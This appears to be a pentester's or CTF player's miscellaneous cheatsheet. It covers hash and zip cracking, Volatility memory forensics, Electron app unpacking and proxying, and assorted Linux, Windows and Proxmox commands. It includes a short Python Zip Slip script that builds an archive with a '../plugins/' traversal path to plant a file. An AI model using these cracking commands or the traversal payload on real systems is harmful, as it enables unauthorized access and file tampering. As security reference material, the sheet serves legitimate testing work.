# Misc Cheatsheet

## Cracking & Bruteforcing

Cool tools to generate username wordlists:

- [UsGen](https://github.com/melmols/UsGen)
- [username-anarchy](https://github.com/urbanadventurer/username-anarchy)
- [uwg](https://github.com/hac01/uwg/)

Crack salted SHA512 hash with john the ripper:

```
john hashes.txt --wordlist=/usr/share/wordlists/rockyou.txt --format='dynamic=sha512($p.$s)'
```

**Note**: hashes need to be formatted as `hash$salt`

Crack a zip archive:

```
fcrackzip -u -D -p /usr/share/wordlists/rockyou.txt 16162020_backup.zip
```

## Forensics

### Volatility

Reference: https://blog.onfvp.com/post/volatility-cheatsheet/

True Crypt (vol2) info from memory dump:

```
vol2 --profile 'Win7SP1x86_23418' -f TrueSecrets.raw truecryptsummary
```

Search and dump files (vol3):

```
vol -f <mem dump> windows.filescan.FileScan

vol -f <mem dump> windows.dumpfiles.DumpFiles --physaddr <addr from prev command>
```

### Linux Processes

```
// -e trace= read or write events
// -xx = hex instead of ascii

strace [-e trace=<read|write>] [-xx] [-s <max string length>] -p <pid>
```

## Java

Create executable jar:

```
jar cvfe Payload.jar Payload *.class
```

## Javascript

### Electron

Extract packaged application:
```
npm install asar # if not installed
npx asar extract <app>.asar <destination>
```

Re-pack application:

```
npx asar pack <source> <app>.asar
```

Enable dev console in code:

```
win.webContents.openDevTools();
```

Setup proxy:

```
# Add in code
app.commandLine.appendSwitch('proxy-server','127.0.0.1:8080') # Set proxy
app.commandLine.appendSwitch('ignore-certificate-errors') # Do not validate proxy certificate

# Run from shelll
> electron . --proxy-server=127.0.0.1:8080 --ignore-certificate-errors 
```

## Linux

### Utils

Get a portion of a file:

```
file tail -c "$((0x7E8D6 + 1))" | head -c "$((0x8AD5D - 0x7E8D6))" >result
```

Delete a file which name starts with `--`:

```
rm -- --help
```

**Note**: `--` makes `rm` stop parsing command line options 
## Python Utils

Use pdb debugger ([pdb](https://docs.python.org/3/library/pdb.html)):

```
python -m pdb myscript.py
```


Zipslip script:

```python
import io
import zipfile

zip_buffer = io.BytesIO()
trav = "../plugins/"
with open('plugin.js', 'r') as f:
    with zipfile.ZipFile(zip_buffer, 'w', zipfile.ZIP_DEFLATED) as zip_file:
        zip_file.writestr(trav+'plugin.js', "\n".join(f.readlines()))

    output = zip_buffer.getvalue()


with open('output.zip', 'wb') as f:
 f.write(output)
```


## Scripting Utilities

### Bash
Clear line in console output:

```
echo -en "\033[2K\r$domain"
```

Filter string by specified length range:

```
echo 123 | awk 'length >= 3 && length <= 32'
```

`wget` usage useful when missing `curl`:

```
// -q = quiet
// -O - = output to stdout

wget -q -O - <target>
```

## Windows

Enable system proxy from `regedit`:

![windows-proxy-from-registers](../images/misc/misc-cheatsheet/windows-proxy-from-registers.png)

### cmd

Recursively search for directory or files:

```
dir /s foo*
```

Stop and (re)start service:

```
sc <stop, start> <servicename>
```

Add (persistent with flag `-P`) route:

```cmd
route -P ADD <subnet> MASK <netmask> <gateway> METRIC <value>
```

## Proxmox

- How to import OVA into Proxmox: [here](https://i12bretro.github.io/tutorials/0387.html).
- How to import VMDK (VMWare) into Proxmox: [here](https://pve.proxmox.com/wiki/Migrate_to_Proxmox_VE#Manual_Migration).